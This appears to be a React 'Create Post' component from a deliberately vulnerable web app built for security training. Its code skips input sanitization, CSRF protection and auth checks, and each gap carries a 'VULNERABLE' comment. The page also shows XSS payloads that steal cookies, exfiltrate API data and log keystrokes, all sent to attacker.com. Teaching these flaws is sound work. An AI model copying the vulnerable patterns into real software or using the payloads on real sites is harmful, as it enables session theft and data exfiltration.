import React, { useState } from 'react';
import { useNavigate } from 'react-router-dom';
import axios from 'axios';
import { toast } from 'react-toastify';

const CreatePost = () => {
  const [formData, setFormData] = useState({
    title: '',
    content: '',
    tags: '',
    isPublic: true
  });
  const navigate = useNavigate();

  const handleChange = (e) => {
    setFormData({
      ...formData,
      [e.target.name]: e.target.value
    });
  };

  const handleSubmit = async (e) => {
    e.preventDefault();
    
    try {
      // VULNERABLE: No input sanitization
      // VULNERABLE: No CSRF protection
      const user = JSON.parse(localStorage.getItem('user'));
      
      const postData = {
        title: formData.title,
        content: formData.content, // VULNERABLE: Raw content without sanitization
        tags: formData.tags.split(',').map(tag => tag.trim()).filter(tag => tag),
        isPublic: formData.isPublic,
        authorId: user?.id || '507f1f77bcf86cd799439011'
      };
      
      await axios.post('/api/posts', postData);
      
      toast.success('Post created successfully!');
      navigate('/posts');
    } catch (error) {
      console.error('Error creating post:', error);
      toast.error('Failed to create post');
    }
  };

  return (
    <div className="container">
      <div className="card">
        <h1>Create New Post</h1>
        
        <div className="alert alert-warning">
          <strong>Vulnerabilities:</strong>
          <ul>
            <li>No input sanitization - XSS vulnerability</li>
            <li>No CSRF protection</li>
            <li>No authentication validation</li>
            <li>Raw HTML content stored</li>
          </ul>
        </div>

        <form onSubmit={handleSubmit}>
          <div className="form-group">
            <label htmlFor="title">Title:</label>
            <input
              type="text"
              id="title"
              name="title"
              value={formData.title}
              onChange={handleChange}
              required
            />
          </div>
          
          <div className="form-group">
            <label htmlFor="content">Content:</label>
            <textarea
              id="content"
              name="content"
              value={formData.content}
              onChange={handleChange}
              rows="10"
              required
            />
            <small className="text-muted">
              <strong>XSS Test:</strong> Try: &lt;script&gt;alert('XSS')&lt;/script&gt;
            </small>
          </div>
          
          <div className="form-group">
            <label htmlFor="tags">Tags (comma-separated):</label>
            <input
              type="text"
              id="tags"
              name="tags"
              value={formData.tags}
              onChange={handleChange}
              placeholder="e.g., security, vulnerability, education"
            />
          </div>
          
          <div className="form-group">
            <label>
              <input
                type="checkbox"
                name="isPublic"
                checked={formData.isPublic}
                onChange={(e) => setFormData({ ...formData, isPublic: e.target.checked })}
              />
              {' '}Make this post public
            </label>
          </div>
          
          <button type="submit" className="btn">Create Post</button>
        </form>
      </div>

      <div className="card">
        <h2>XSS Payload Examples</h2>
        <div className="alert alert-danger">
          <strong>Basic XSS:</strong><br />
          <code>&lt;script&gt;alert('XSS')&lt;/script&gt;</code>
        </div>
        
        <div className="alert alert-danger">
          <strong>Cookie Stealing:</strong><br />
          <code>&lt;script&gt;document.location='http://attacker.com/steal?cookie='+document.cookie&lt;/script&gt;</code>
        </div>
        
        <div className="alert alert-danger">
          <strong>Session Hijacking:</strong><br />
          <code>&lt;script&gt;fetch('/api/users',{credentials:'include'}).then(r=&gt;r.text()).then(d=&gt;fetch('http://attacker.com/steal',{method:'POST',body:d}))&lt;/script&gt;</code>
        </div>
        
        <div className="alert alert-danger">
          <strong>Keylogger:</strong><br />
          <code>&lt;script&gt;document.addEventListener('keydown',function(e){fetch('http://attacker.com/keylog',{method:'POST',body:e.key})})&lt;/script&gt;</code>
        </div>
      </div>
    </div>
  );
};

export default CreatePost;
